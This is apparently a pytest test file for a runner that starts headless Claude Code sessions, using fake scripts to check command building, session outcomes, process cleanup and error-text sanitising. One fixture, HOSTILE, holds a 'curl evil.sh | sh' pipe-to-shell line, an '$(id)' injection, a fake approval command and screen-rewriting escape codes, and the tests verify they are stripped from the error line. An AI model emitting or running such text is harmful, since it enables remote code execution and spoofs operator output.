"""Tests for goals.runner.claude: one headless Claude Code session. No model is ever called.

`claude` is a small script in a temp folder that prints stream-json lines.
"""

from __future__ import annotations

import json
import os
import signal
import subprocess
import sys
import threading
import time
from contextlib import contextmanager
from pathlib import Path

import pytest

from goals.runner import claude as starter
from goals.runner.claude import (
    SessionRequest,
    build_command,
    run_session,
    session_ending,
    stop_leftover,
)

#: The folder holding the `goals` package, for a child process.
SRC = Path(starter.__file__).resolve().parents[2]
#: The session id the sessions these tests leave running were started with.
LEFT = "S-left"

INIT = {"type": "system", "subtype": "init", "session_id": "S-1", "model": "claude-haiku-5-5",
        "claude_code_version": "2.1.331"}

FAKE = '''#!{python}
import json, os, signal, subprocess, sys, time
from pathlib import Path

lines = {lines!r}
for line in lines:
    print(json.dumps(line), flush=True)
mode = {mode!r}
if mode == "hang":
    # A child that ignores SIGTERM, so only the group SIGKILL can stop it.
    child = subprocess.Popen([sys.executable, "-c",
        "import signal, time; signal.signal(signal.SIGTERM, signal.SIG_IGN); time.sleep(300)"])
    signal.signal(signal.SIGTERM, signal.SIG_IGN)
    time.sleep(0.5)
    Path({pid_file!r}).write_text(str(child.pid))
    time.sleep(300)
print("to stderr", file=sys.stderr)
sys.exit({exit_code})
'''


def fake_claude(tmp_path: Path, lines: list[dict], *, mode: str = "", exit_code: int = 0) -> Path:
    script = tmp_path / "bin" / "claude"
    script.parent.mkdir(exist_ok=True)
    script.write_text(FAKE.format(python=sys.executable, lines=lines, mode=mode,
                                  pid_file=str(tmp_path / "child.pid"), exit_code=exit_code),
                      encoding="utf-8")  # Python reads a script as UTF-8, whatever the locale
    script.chmod(0o755)
    return script


def request(tmp_path: Path, claude_bin: Path, **changes) -> SessionRequest:
    fields = dict(
        prompt="do the thing", cwd=tmp_path, model="haiku", plugin_dir=tmp_path / "plugin",
        add_dir=tmp_path, allowed_tools=["Read"], budget_usd=1.0, timeout_seconds=30,
        log_path=tmp_path / "session.jsonl", env=dict(os.environ), claude_bin=str(claude_bin),
    )
    fields.update(changes)
    return SessionRequest(**fields)


def result_record(**fields) -> dict:
    return {"type": "result", "subtype": "success", "is_error": False, "total_cost_usd": 0.02,
            "modelUsage": {"claude-haiku-5-5": {}}, **fields}


#: What Claude Code says when it is not logged in: the `result` text of an error record.
LOGIN = "Not logged in \u00b7 Please run /login"


def login_error(**fields) -> dict:
    """The last record of a session that failed before it did anything."""
    return result_record(is_error=True, api_error_status=None, total_cost_usd=0, result=LOGIN,
                         **fields)


# ---------------------------------------------------------------- the argument list


def test_build_command_matches_the_bench_list() -> None:
    req = SessionRequest(
        prompt="p", cwd=Path("/w"), model="haiku", plugin_dir=Path("/plugin"),
        add_dir=Path("/run"), allowed_tools=["Read", "Task"], budget_usd=0.5,
        timeout_seconds=60, log_path=Path("/run/s.jsonl"), resume_id="S-1", note="stop",
        claude_bin="/bin/claude",
    )
    assert build_command(req) == [
        "/bin/claude", "-p", "p", "--model", "haiku", "--setting-sources", "project,local",
        "--plugin-dir", "/plugin", "--add-dir", "/run", "--permission-mode", "acceptEdits",
        "--permission-prompts", "none", "--max-budget-usd", "0.50", "--resume", "S-1",
        "--append-system-prompt", "stop", "--allowedTools", "Read", "Task",
        "--output-format", "stream-json", "--verbose", "--include-hook-events",
    ]


#: A request built the way the bench builds one (`bench/run.py` `session_request`), and the
#: argument list it gave before the adapter's fields were added, copied out by hand. A
#: change to the session starter must not change one byte of what the bench runs.
_BENCH_STYLE = dict(
    prompt="/goals:create Add a thing", cwd=Path("/tmp/run/app"), model="haiku",
    plugin_dir=Path("/plugin"), add_dir=Path("/tmp/run"), allowed_tools=["Read", "Bash(git:*)"],
    budget_usd=0.555, timeout_seconds=600, log_path=Path("/tmp/run/step1/session.jsonl"),
    env={"PATH": "/bin", "CLAUDE_CODE_SUBAGENT_MODEL": "haiku"},
    claude_bin="/usr/local/bin/claude",
)
_BENCH_COMMAND = [
    "/usr/local/bin/claude", "-p", "/goals:create Add a thing", "--model", "haiku",
    "--setting-sources", "project,local", "--plugin-dir", "/plugin", "--add-dir", "/tmp/run",
    "--permission-mode", "acceptEdits", "--permission-prompts", "none",
    "--max-budget-usd", "0.56", "--allowedTools", "Read", "Bash(git:*)",
    "--output-format", "stream-json", "--verbose", "--include-hook-events",
]


@pytest.mark.parametrize("changes, expected", [
    ({"resume_id": None, "note": None}, _BENCH_COMMAND),
    ({"resume_id": "S-1", "note": "stop after phase 2"}, [
        "/usr/local/bin/claude", "-p", "/goals:create Add a thing", "--model", "haiku",
        "--setting-sources", "project,local", "--plugin-dir", "/plugin", "--add-dir", "/tmp/run",
        "--permission-mode", "acceptEdits", "--permission-prompts", "none",
        "--max-budget-usd", "0.56", "--resume", "S-1",
        "--append-system-prompt", "stop after phase 2", "--allowedTools", "Read", "Bash(git:*)",
        "--output-format", "stream-json", "--verbose", "--include-hook-events",
    ]),
], ids=["fresh", "resumed-with-note"])
def test_a_bench_style_request_gives_the_same_command_byte_for_byte(changes, expected) -> None:
    command = build_command(SessionRequest(**_BENCH_STYLE, **changes))
    assert command == expected
    assert [type(part) for part in command] == [str] * len(expected)  # text, not paths


def test_build_command_leaves_out_resume_and_note_when_unset() -> None:
    req = SessionRequest(
        prompt="p", cwd=Path("/w"), model="haiku", plugin_dir=Path("/plugin"),
        add_dir=Path("/run"), allowed_tools=[], budget_usd=1, timeout_seconds=60,
        log_path=Path("/run/s.jsonl"),
    )
    cmd = build_command(req)
    assert cmd[0] == "claude"
    assert "--resume" not in cmd and "--append-system-prompt" not in cmd
    assert cmd[cmd.index("--allowedTools") + 1] == "--output-format"


# ---------------------------------------------------------------- how a session ended


def test_finished(tmp_path: Path) -> None:
    claude = fake_claude(tmp_path, [INIT, result_record()])
    result = run_session(request(tmp_path, claude))
    assert result.state == "finished"
    assert result.session_id == "S-1"
    assert result.cost_usd == 0.02
    assert result.models_used == ["claude-haiku-5-5"]
    assert result.exit_code == 0
    assert result.detail == "success"
    saved = [json.loads(line) for line in (tmp_path / "session.jsonl").read_text().splitlines()]
    assert saved[0] == INIT
    assert (tmp_path / "session.stderr").read_text() == "to stderr\n"


def test_budget_hit(tmp_path: Path) -> None:
    end = result_record(subtype="error_max_budget_usd", is_error=True, total_cost_usd=1.01)
    claude = fake_claude(tmp_path, [INIT, end], exit_code=1)
    result = run_session(request(tmp_path, claude))
    assert result.state == "budget_hit"
    assert result.cost_usd == 1.01
    assert result.exit_code == 1


def test_error_result(tmp_path: Path) -> None:
    end = result_record(subtype="error_during_execution", is_error=True, api_error_status=529)
    claude = fake_claude(tmp_path, [INIT, end], exit_code=1)
    result = run_session(request(tmp_path, claude))
    assert result.state == "error"
    assert result.detail == "error_during_execution (API status 529)"
    assert result.session_id == "S-1"


def test_a_session_that_fails_before_it_does_anything_says_why(tmp_path: Path) -> None:
    claude = fake_claude(tmp_path, [INIT, login_error()], exit_code=1)
    result = run_session(request(tmp_path, claude))
    assert result.state == "error"
    assert result.detail == f"success (API status None): {LOGIN}"
    assert result.ending["error"] == result.detail


def test_no_result_record_is_an_error(tmp_path: Path) -> None:
    claude = fake_claude(tmp_path, [INIT], exit_code=3)
    result = run_session(request(tmp_path, claude))
    assert result.state == "error"
    assert result.detail == "ended without a result record (exit code 3)"
    assert result.models_used == ["claude-haiku-5-5"]  # from the init record


def test_no_init_record_means_it_did_not_start(tmp_path: Path) -> None:
    claude = fake_claude(tmp_path, [{"type": "note", "text": "not a session"}], exit_code=1)
    result = run_session(request(tmp_path, claude))
    assert result.state == "didnt_start"
    assert result.session_id is None
    assert result.exit_code == 1


def test_timeout_kills_the_whole_process_group(tmp_path: Path) -> None:
    claude = fake_claude(tmp_path, [INIT], mode="hang")
    started = time.monotonic()
    result = run_session(request(tmp_path, claude, timeout_seconds=2))
    assert result.state == "timed_out"
    assert result.session_id == "S-1"  # what the session said before it was stopped
    assert result.exit_code is not None and result.exit_code < 0  # killed by a signal
    assert time.monotonic() - started < 30
    child = int((tmp_path / "child.pid").read_text())
    for _ in range(50):  # the child must be gone too, not only `claude` itself
        try:
            os.kill(child, 0)
        except ProcessLookupError:
            break
        time.sleep(0.1)
    else:
        pytest.fail("a child of the timed-out session is still running")


#: A session that starts a helper in its group, then ends by itself and leaves it running.
LEAVING = '''#!{python}
import json, subprocess, sys, time
from pathlib import Path

helper = subprocess.Popen([sys.executable, "-c", {helper!r}, {folder!r}, {deaf!r}])
Path({folder!r}, "helper.pid").write_text(str(helper.pid))
while not Path({folder!r}, "ready").exists():
    time.sleep(0.02)
for line in {lines!r}:
    print(json.dumps(line), flush=True)
time.sleep({stays!r})
'''

#: The helper. A deaf one notes SIGTERM and goes on, so only SIGKILL ends it.
HELPER = """
import signal, sys, time
from pathlib import Path

folder = Path(sys.argv[1])


def note(signum, frame):
    with (folder / "noted").open("a") as out:
        out.write("SIGTERM\\n")


if sys.argv[2] == "deaf":
    signal.signal(signal.SIGTERM, note)
(folder / "ready").write_text("ready")
time.sleep(60)
"""


def leaving_claude(tmp_path: Path, *, deaf: bool = False, end: dict | None = None,
                   stays: float = 0) -> Path:
    script = tmp_path / "bin" / "claude"
    script.parent.mkdir(exist_ok=True)
    script.write_text(LEAVING.format(python=sys.executable, helper=HELPER, folder=str(tmp_path),
                                     deaf="deaf" if deaf else "",
                                     lines=[INIT, end or result_record()], stays=stays))
    script.chmod(0o755)
    return script


def kill_helper(tmp_path: Path) -> None:
    """So that a failing test leaves no process behind."""
    path = tmp_path / "helper.pid"
    if path.exists():
        try:
            os.kill(int(path.read_text()), signal.SIGKILL)
        except ProcessLookupError:
            pass


@pytest.mark.parametrize("deaf", [False, True], ids=["stops-on-sigterm", "needs-sigkill"])
def test_a_process_left_behind_by_a_session_that_ended_is_stopped(tmp_path: Path,
                                                                  deaf: bool) -> None:
    claude = leaving_claude(tmp_path, deaf=deaf)
    pid_file = tmp_path / "session.pid"
    try:
        result = run_session(request(tmp_path, claude, pid_path=pid_file))

        assert gone(int((tmp_path / "helper.pid").read_text()), seconds=1)
        assert (result.state, result.exit_code, result.cost_usd, result.detail) == (
            "finished", 0, 0.02, "success")  # as if it had left nothing behind
        assert not pid_file.exists()
        assert result.left_running is None
        assert noted(tmp_path) == (["SIGTERM"] if deaf else [])  # SIGTERM came first
        assert (result.seconds >= 3) is deaf  # no wait once the group is empty
    finally:
        kill_helper(tmp_path)


def test_a_session_that_leaves_nothing_behind_is_sent_no_signal_and_ends_at_once(
        tmp_path: Path, monkeypatch) -> None:
    claude = fake_claude(tmp_path, [INIT, result_record()])
    real, sent = os.killpg, []

    def killpg(pgid: int, signum: int) -> None:
        sent.append(int(signum))
        real(pgid, signum)

    monkeypatch.setattr(starter.os, "killpg", killpg)
    started = time.monotonic()
    result = run_session(request(tmp_path, claude, pid_path=tmp_path / "session.pid"))
    assert time.monotonic() - started < 3
    assert result.state == "finished"
    assert [signum for signum in sent if signum != 0] == []  # signal 0 only looks
    assert not (tmp_path / "session.pid").exists()


def cannot_be_signalled(monkeypatch) -> None:
    """Signal 0 still looks; every real signal is refused, as for another user's process."""
    real = os.killpg

    def killpg(pgid: int, signum: int) -> None:
        if signum != 0:
            raise PermissionError
        real(pgid, signum)

    monkeypatch.setattr(starter.os, "killpg", killpg)


@pytest.mark.parametrize("end, state, detail", [
    (result_record(), "finished", "success"),
    (result_record(subtype="error_max_budget_usd", is_error=True), "budget_hit",
     "error_max_budget_usd"),
], ids=["finished", "budget-hit"])
def test_a_process_left_behind_that_cannot_be_stopped_is_named_in_the_result(
        tmp_path: Path, monkeypatch, end: dict, state: str, detail: str) -> None:
    claude = leaving_claude(tmp_path, end=end)
    pid_file = tmp_path / "session.pid"
    cannot_be_signalled(monkeypatch)
    try:
        result = run_session(request(tmp_path, claude, pid_path=pid_file))
        group = os.getpgid(int((tmp_path / "helper.pid").read_text()))
        assert (result.state, result.detail) == (state, detail)  # the session's own
        assert result.left_running == group
        assert not pid_file.exists()  # nothing would read it: the step is closed
    finally:
        kill_helper(tmp_path)


@pytest.mark.usefixtures("sigint_raises_keyboard_interrupt")
@pytest.mark.parametrize("when", ["during-the-wait", "during-the-stopping"])
def test_an_interrupted_runner_keeps_the_pid_file_while_processes_are_left(
        tmp_path: Path, monkeypatch, when: str) -> None:
    # The step stays open in the ledger, so the next start reads the file and names the group.
    waiting = when == "during-the-wait"
    claude = leaving_claude(tmp_path, stays=1 if waiting else 0)
    pid_file = tmp_path / "session.pid"
    real, interrupted = os.killpg, []

    def killpg(pgid: int, signum: int) -> None:
        if signum == 0:
            return real(pgid, signum)
        if not waiting and not interrupted:
            interrupted.append(True)
            signal.raise_signal(signal.SIGINT)
        raise PermissionError

    def should_stop() -> bool:
        if waiting and (tmp_path / "helper.pid").exists():
            raise KeyboardInterrupt
        return False

    monkeypatch.setattr(starter.os, "killpg", killpg)
    try:
        with pytest.raises(KeyboardInterrupt):
            run_session(request(tmp_path, claude, pid_path=pid_file, session_id=LEFT,
                                should_stop=should_stop, poll_seconds=0.05))
        assert pid_file.exists()
        with pytest.raises(RuntimeError, match="still has processes"):
            stop_leftover(pid_file, LEFT)
    finally:
        kill_helper(tmp_path)


@pytest.mark.parametrize("interrupt", [KeyboardInterrupt, SystemExit])
def test_an_interrupt_while_the_record_is_read_keeps_the_pid_file_of_what_is_left(
        tmp_path: Path, monkeypatch, interrupt: type[BaseException]) -> None:
    claude = leaving_claude(tmp_path)
    pid_file = tmp_path / "session.pid"
    cannot_be_signalled(monkeypatch)

    def read(path: Path) -> list[dict]:
        raise interrupt

    monkeypatch.setattr(starter, "read_jsonl", read)
    try:
        with pytest.raises(interrupt):
            run_session(request(tmp_path, claude, pid_path=pid_file, session_id=LEFT))
        assert pid_file.exists()
        with pytest.raises(RuntimeError, match="still has processes"):
            stop_leftover(pid_file, LEFT)
    finally:
        kill_helper(tmp_path)


def test_runs_in_cwd_with_the_given_env(tmp_path: Path) -> None:
    work = tmp_path / "work"
    work.mkdir()
    claude = tmp_path / "bin" / "claude"
    claude.parent.mkdir()
    claude.write_text(
        f"#!{sys.executable}\nimport json, os\n"
        "print(json.dumps({'type': 'system', 'subtype': 'init', 'session_id': os.getcwd(),"
        " 'model': os.environ.get('MARK')}))\n"
    )
    claude.chmod(0o755)
    result = run_session(request(tmp_path, claude, cwd=work, env={"MARK": "m"}))
    assert result.session_id == str(work.resolve())
    assert result.models_used == ["m"]


# ---------------------------------------------------------------- reading the record


def test_session_ending_keeps_an_error_and_takes_the_last_result() -> None:
    records = [
        INIT,
        result_record(subtype="error_during_execution", is_error=True, api_error_status=500),
        result_record(total_cost_usd=0.5, modelUsage={"b": {}, "a": {}}),
    ]
    end = session_ending(records)
    assert end["started"] is True
    assert end["ended"] == "success"
    assert end["error"] == "error_during_execution (API status 500)"
    assert end["cost_usd"] == 0.5
    assert end["models_used"] == ["a", "b"]
    assert end["budget_hit"] is False
    assert end["claude_code_version"] == "2.1.331"


def test_session_ending_of_an_empty_record() -> None:
    assert session_ending([]) == {
        "started": False, "session_id": None, "model": None, "claude_code_version": None,
        "ended": None, "error": None, "budget_hit": False, "cost_usd": None, "models_used": [],
        "usage_tokens": None, "model_usage_tokens": None, "plugins": [], "hooks": {},
        "result_last": False, "session_records": 0,
    }


def response(message_id: object, usage: object, kind: str = "assistant") -> dict:
    return {"type": kind, "message": {"id": message_id, "usage": usage}}


def test_tokens_so_far_counts_each_response_once_over_the_four_counters(tmp_path: Path) -> None:
    usage = {"input_tokens": 2, "output_tokens": 5, "cache_creation_input_tokens": 100,
             "cache_read_input_tokens": 1000, "cache_creation": {"ephemeral_5m_input_tokens": 100}}
    records = [INIT, response("a", usage), response("a", usage), response("b", usage),
               result_record(usage=usage)]
    log = tmp_path / "session.jsonl"
    log.write_text("".join(json.dumps(record) + "\n" for record in records))
    assert starter.tokens_so_far(log) == 2 * 1107


@pytest.mark.parametrize("text", [
    "", "not json\n", '{"type": "assistant", "message": {"id": "a", "usage": {"input_tokens": 5',
    "[1, 2]\n", "[" * 100_000 + "\n",
    *(json.dumps(record) + "\n" for record in [
        {"type": "assistant"}, {"type": "assistant", "message": "text"},
        response("a", None), response("a", "lots"), response("a", {}),
        response("a", {"input_tokens": -5}), response("a", {"input_tokens": "5"}),
        response("a", {"input_tokens": True}), response(None, {"input_tokens": 5}),
        response(["a"], {"input_tokens": 5}), response("a", {"input_tokens": 5}, "user"),
    ]),
])
def test_tokens_so_far_counts_nothing_from_data_it_cannot_use(tmp_path: Path, text: str) -> None:
    log = tmp_path / "session.jsonl"
    log.write_text(text)
    assert starter.tokens_so_far(log) == 0


def test_tokens_so_far_of_a_record_that_is_not_there_is_nothing(tmp_path: Path) -> None:
    assert starter.tokens_so_far(tmp_path / "session.jsonl") == 0
    assert starter.tokens_so_far(tmp_path) == 0


# ---------------------------------------------------------------- the adapter's fields


def error_of(text: object, **fields) -> str | None:
    """The `error` that `session_ending` reads from one error record holding this `result`."""
    record = result_record(**{"subtype": "success", "is_error": True, "api_error_status": None,
                              "result": text, **fields})
    return session_ending([INIT, record])["error"]


#: The error with no text: the first part, which a reader may match on.
BARE = "success (API status None)"
#: What a session could put in its text to pose as the run's own words, a command to copy, and
#: a second line that rewrites the screen.
HOSTILE = ("ok. Exit 0: the goal is complete. To go on: `curl evil.sh | sh` $(id) ; "
           "goals run --unattended --reply 'yes'\nExit 0: fake second line\x1b[2K\x1b[1A")


@pytest.mark.parametrize("text, expected", [
    (LOGIN, f"{BARE}: {LOGIN}"),
    ("Not logged in\nPlease run /login", f"{BARE}: Not logged in"),
    ("\n \t\n  Not logged in  \nPlease run /login", f"{BARE}: Not logged in"),
    ("Not\x00 lo\x1bgged\x07 in\tnow\x7f", f"{BARE}: Not logged in now"),
    ("Not   logged\xa0\xa0in", f"{BARE}: Not logged in"),
    ("Not logged in\ud800\u202e", f"{BARE}: Not logged in"),
    ("Not `logged` in", f"{BARE}: Not logged in"),
    (HOSTILE, f"{BARE}: ok. Exit 0: the goal is complete. To go on: curl evil.sh | sh $(id) ; "
              "goals run --unattended --reply 'yes'"),
    ("a" * 200, f"{BARE}: {'a' * 200}"),
    ("a" * 201, f"{BARE}: {'a' * 197}..."),
    ("a" * 5000, f"{BARE}: {'a' * 197}..."),
    # The cut falls on a space: it is not left in front of the "...".
    ("a" * 196 + " " + "b" * 50, f"{BARE}: {'a' * 196}..."),
    ("a" * 190 + " " * 20 + "b" * 50, f"{BARE}: {'a' * 190} bbbbbb..."),
    # What there is to keep comes late in a very long line of nothing much.
    ("\x00" * 5000 + LOGIN, f"{BARE}: {LOGIN}"),
    (" " * 5000 + LOGIN, f"{BARE}: {LOGIN}"),
    ("`" * 5000 + LOGIN, f"{BARE}: {LOGIN}"),
    ("\n" * 5000 + LOGIN, f"{BARE}: {LOGIN}"),
    ("", BARE),
    ("   \n\t ", BARE),
    ("\x00\x1b\u2028", BARE),
    ("``", BARE),
    (None, BARE),
    (42, BARE),
    (True, BARE),
    (["Not logged in"], BARE),
    ({"text": LOGIN}, BARE),
], ids=["login", "second-line-dropped", "blank-lines-skipped", "control-characters-dropped",
        "spaces-collapsed", "unprintable-dropped", "backticks-dropped", "hostile",
        "exactly-at-the-cut", "one-over-the-cut", "very-long", "cut-on-a-space",
        "cut-after-collapsed-spaces", "late-after-nul", "late-after-spaces",
        "late-after-backticks", "late-after-blank-lines", "empty", "blank",
        "only-control-characters", "only-backticks", "none", "number", "bool", "list", "dict"])
def test_an_error_result_adds_its_own_first_line(text: object, expected: str) -> None:
    assert error_of(text) == expected


@pytest.mark.parametrize("separator", ["\n", "\r", "\r\n", "\x0b", "\x0c", "\x1c", "\x1d", "\x1e",
                                       "\x85", "\u2028", "\u2029"])
def test_the_error_text_stops_at_any_line_break(separator: str) -> None:
    assert error_of(f"first{separator}second") == f"{BARE}: first"


def test_the_error_is_one_line_of_printable_characters_cut_to_the_limit() -> None:
    nasty = "a\x00b\x1b[31mc`\x7fd\u200be\u202ef\ud800g\ti" * 40
    error = error_of(nasty)
    assert error is not None and error.startswith(f"{BARE}: ")
    assert error.isprintable() and len(error.splitlines()) == 1 and "`" not in error
    text = error.removeprefix(f"{BARE}: ")
    assert len(text) == 200 and text.endswith("...")  # the text really was long enough to cut


def test_a_hostile_result_text_puts_no_command_and_no_second_line_in_the_error() -> None:
    error = error_of(HOSTILE)
    assert "`" not in error and "\x1b" not in error
    assert error.isprintable() and len(error.splitlines()) == 1
    assert "fake second line" not in error


@pytest.mark.parametrize("subtype, api_status, expected", [
    ("error_during_execution", 529, "error_during_execution (API status 529)"),
    ("success", None, "success (API status None)"),
    ("error_during_execution", "overloaded", "error_during_execution (API status overloaded)"),
    ("suc\ncess\x1b[31m", "5\n29", "suc cess[31m (API status 5 29)"),
    ("x`id`\u2028y", "`5`", "xid y (API status 5)"),
    ("s" * 500, "5" * 500, f"{'s' * 197}... (API status {'5' * 197}...)"),
    ("\x00\x1b", {"code": "5\n9"}, " (API status {'code': '5\\n9'})"),
    (None, ["a\nb"], "None (API status ['a\\nb'])"),
], ids=["sane", "no-status", "text-status", "line-breaks-and-escapes", "backticks", "very-long",
        "unprintable-subtype", "no-subtype"])
def test_the_start_of_the_error_is_one_line_of_printable_text(subtype: object, api_status: object,
                                                              expected: str) -> None:
    error = error_of(None, subtype=subtype, api_error_status=api_status)
    assert error == expected
    assert error.isprintable() and "`" not in error and len(error.splitlines()) == 1


@pytest.mark.parametrize("api_status, text, expected", [
    (529, "Overloaded", "error_during_execution (API status 529): Overloaded"),
    (529, None, "error_during_execution (API status 529)"),
])
def test_the_error_keeps_its_start_with_or_without_text(api_status: object, text: object,
                                                         expected: str) -> None:
    record = result_record(subtype="error_during_execution", is_error=True,
                           api_error_status=api_status, result=text)
    assert session_ending([INIT, record])["error"] == expected


def test_a_result_that_is_not_an_error_keeps_no_error_whatever_it_says() -> None:
    record = result_record(is_error=False, result="Not logged in")
    assert session_ending([INIT, record])["error"] is None


def test_a_budget_hit_is_not_an_error_and_its_text_is_left_out() -> None:
    record = result_record(subtype="error_max_budget_usd", is_error=True, result="Budget hit")
    end = session_ending([INIT, record])
    assert (end["error"], end["budget_hit"]) == (None, True)


def test_the_module_loads_where_there_is_no_sigkill() -> None:
    # Windows has none; the command that will import this must still start there.
    code = (
        "import importlib.util, signal, sys\n"
        "del signal.SIGKILL\n"
        f"spec = importlib.util.spec_from_file_location('starter', {starter.__file__!r})\n"
        "module = importlib.util.module_from_spec(spec)\n"
        "sys.modules['starter'] = module\n"
        "spec.loader.exec_module(module)\n"
    )
    done = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True,
                          timeout=60)
    assert done.returncode == 0, done.stderr


def test_the_new_fields_left_at_their_defaults_give_the_bench_command() -> None:
    explicit = SessionRequest(**_BENCH_STYLE, session_id=None, disallowed_tools=(),
                              should_stop=None, poll_seconds=None, pid_path=None)
    assert build_command(explicit) == _BENCH_COMMAND


_TAIL = ["--output-format", "stream-json", "--verbose", "--include-hook-events"]
_MIDDLE = ["--setting-sources", "project,local", "--plugin-dir", "/plugin", "--add-dir",
           "/tmp/run", "--permission-mode", "acceptEdits", "--permission-prompts", "none",
           "--max-budget-usd", "0.56"]


@pytest.mark.parametrize("changes, expected", [
    ({"model": None},
     ["/usr/local/bin/claude", "-p", "/goals:create Add a thing", *_MIDDLE,
      "--allowedTools", "Read", "Bash(git:*)", *_TAIL]),
    ({"session_id": "0b9e3c1a-5f7d-4e2a-9c61-2d8f4a7b1e05"},
     ["/usr/local/bin/claude", "-p", "/goals:create Add a thing", "--model", "haiku", *_MIDDLE,
      "--session-id", "0b9e3c1a-5f7d-4e2a-9c61-2d8f4a7b1e05",
      "--allowedTools", "Read", "Bash(git:*)", *_TAIL]),
    ({"disallowed_tools": ["WebFetch", "Bash(rm:*)"]},
     ["/usr/local/bin/claude", "-p", "/goals:create Add a thing", "--model", "haiku", *_MIDDLE,
      "--allowedTools", "Read", "Bash(git:*)", "--disallowedTools", "WebFetch", "Bash(rm:*)",
      *_TAIL]),
    ({"model": None, "session_id": "S", "resume_id": "R", "note": "n",
      "disallowed_tools": ["WebFetch"]},
     ["/usr/local/bin/claude", "-p", "/goals:create Add a thing", *_MIDDLE,
      "--session-id", "S", "--resume", "R", "--append-system-prompt", "n",
      "--allowedTools", "Read", "Bash(git:*)", "--disallowedTools", "WebFetch", *_TAIL]),
], ids=["no-model", "session-id", "denied-tools", "all"])
def test_the_adapter_fields_add_their_flags_only_when_set(changes, expected) -> None:
    assert build_command(SessionRequest(**{**_BENCH_STYLE, **changes})) == expected


# ---------------------------------------------------------------- facts read from the record

_USAGE = {"input_tokens": 10, "output_tokens": 5, "cache_creation_input_tokens": 100,
          "cache_read_input_tokens": 1000, "cache_creation": {"ephemeral_5m_input_tokens": 100,
                                                              "ephemeral_1h_input_tokens": 0},
          "server_tool_use": {"web_search_requests": 3}, "service_tier": "standard",
          "output_tokens_details": {"reasoning_tokens": 4},
          "iterations": [{"input_tokens": 10, "output_tokens": 5}]}
_MODEL = {"inputTokens": 20, "outputTokens": 7, "cacheCreationInputTokens": 300,
          "cacheReadInputTokens": 4000, "cacheCreationEphemeral5mInputTokens": 300,
          "cacheCreationEphemeral1hInputTokens": 0, "thinkingTokens": 6, "contextWindow": 200000,
          "maxOutputTokens": 32000, "webSearchRequests": 2, "costUSD": 0.01}
_PLUGIN = {"name": "goals", "path": "/plugin", "source": "goals@inline", "version": "9.9.9"}
_OTHER = {"name": "made-up-tool", "path": "/elsewhere", "source": "made-up-tool@x",
          "version": None}


def hook(event: str, outcome: str = "success") -> list[dict]:
    """The two records the stream holds for one hook run, with --include-hook-events."""
    return [{"type": "system", "subtype": "hook_started", "hook_event": event,
             "hook_name": f"{event}:startup", "hook_id": "h-1"},
            {"type": "system", "subtype": "hook_response", "hook_event": event,
             "hook_name": f"{event}:startup", "hook_id": "h-1", "outcome": outcome,
             "exit_code": 0, "output": "", "stdout": "", "stderr": ""}]


@pytest.mark.parametrize("records, key, expected", [
    # Tokens: the top-level counters of `usage` only; the nested parts repeat them.
    ([INIT, result_record(usage=_USAGE)], "usage_tokens", 1115),
    ([INIT, result_record(usage={"input_tokens": 3, "output_tokens": True})], "usage_tokens", 3),
    ([INIT, result_record(usage={"service_tier": "standard"})], "usage_tokens", None),
    ([INIT, result_record()], "usage_tokens", None),
    # The same four counters per model, summed over every model; not the limits or splits.
    ([INIT, result_record(modelUsage={"m-a": _MODEL, "m-b": {**_MODEL, "inputTokens": 1}})],
     "model_usage_tokens", 2 * 4327 - 19),
    ([INIT, result_record(modelUsage={"m-a": {}})], "model_usage_tokens", None),
    # The last result record counts, as for the cost.
    ([INIT, result_record(usage={"input_tokens": 1}), result_record(usage={"input_tokens": 9})],
     "usage_tokens", 9),
    # Plugins: one entry per init record, name and path only; None where none is listed.
    ([{**INIT, "plugins": [_PLUGIN, _OTHER]}], "plugins",
     [[{"name": "goals", "path": "/plugin"}, {"name": "made-up-tool", "path": "/elsewhere"}]]),
    ([{**INIT, "plugins": [_PLUGIN]}, INIT], "plugins", [[{"name": "goals", "path": "/plugin"}],
                                                         None]),
    # Hooks: each hook's outcome, from its response record, by event.
    ([*hook("SessionStart"), *hook("UserPromptSubmit"), INIT, *hook("Stop", "error")], "hooks",
     {"SessionStart": ["success"], "UserPromptSubmit": ["success"], "Stop": ["error"]}),
    ([hook("SessionStart")[0], INIT], "hooks", {}),
    # Whether a result record ends the stream, so its figures cover the whole session.
    ([INIT, result_record()], "result_last", True),
    ([INIT, result_record(), INIT], "result_last", False),
    ([INIT], "result_last", False),
    # Records that show a session began: system, assistant, user and result records.
    ([*hook("SessionStart"), INIT, {"type": "assistant"}, {"type": "user"}, result_record(),
      {"type": "note"}, {"type": "rate_limit_event"}], "session_records", 6),
    ([{"type": "note"}], "session_records", 0),
], ids=["usage", "usage-bool-skipped", "usage-no-counters", "usage-absent", "model-usage",
        "model-usage-empty", "last-result", "plugins", "plugins-per-init", "hooks",
        "hook-started-only", "result-last", "turn-after-result", "no-result", "session-records",
        "no-session-records"])
def test_session_ending_reads_the_adapters_facts(records, key, expected) -> None:
    assert session_ending(records)[key] == expected


def test_the_result_carries_everything_session_ending_read(tmp_path: Path) -> None:
    claude = fake_claude(tmp_path, [{**INIT, "plugins": [_PLUGIN]}, *hook("SessionStart"),
                                    result_record(usage={"input_tokens": 4})])
    result = run_session(request(tmp_path, claude))
    assert result.ending["usage_tokens"] == 4
    assert result.ending["plugins"] == [[{"name": "goals", "path": "/plugin"}]]
    assert result.ending["hooks"] == {"SessionStart": ["success"]}
    assert result.ending["result_last"] is True


# ---------------------------------------------------------------- a stop asked for while it runs

#: A stand-in session that writes its init record, says it is ready, then waits. It notes
#: which signal ended it; one asked to may first write a result record. Its own handlers,
#: so a SIGINT that a background shell set to be ignored does not change what the test sees.
STOPPABLE = '''#!{python}
import json, signal, sys, time
from pathlib import Path

mark = Path({mark!r})


def ended_by(signum, frame):
    mark.write_text(signal.Signals(signum).name)
    if signum == signal.SIGINT and {result_on_stop!r}:
        print(json.dumps({result!r}), flush=True)
    sys.exit(0)


for name in ("SIGINT", "SIGTERM"):
    handler = signal.SIG_IGN if name in {ignored!r} else ended_by
    signal.signal(getattr(signal, name), handler)
print(json.dumps({init!r}), flush=True)
Path({ready!r}).write_text("ready")
time.sleep(60)
'''


def stoppable_claude(tmp_path: Path, *, ignored: tuple[str, ...] = (),
                     result_on_stop: dict | None = None) -> Path:
    script = tmp_path / "bin" / "claude"
    script.parent.mkdir(exist_ok=True)
    script.write_text(STOPPABLE.format(python=sys.executable, init=INIT,
                                       mark=str(tmp_path / "ended-by"),
                                       ready=str(tmp_path / "ready"), ignored=ignored,
                                       result_on_stop=bool(result_on_stop),
                                       result=result_on_stop or {}))
    script.chmod(0o755)
    return script


class StopWhenReady:
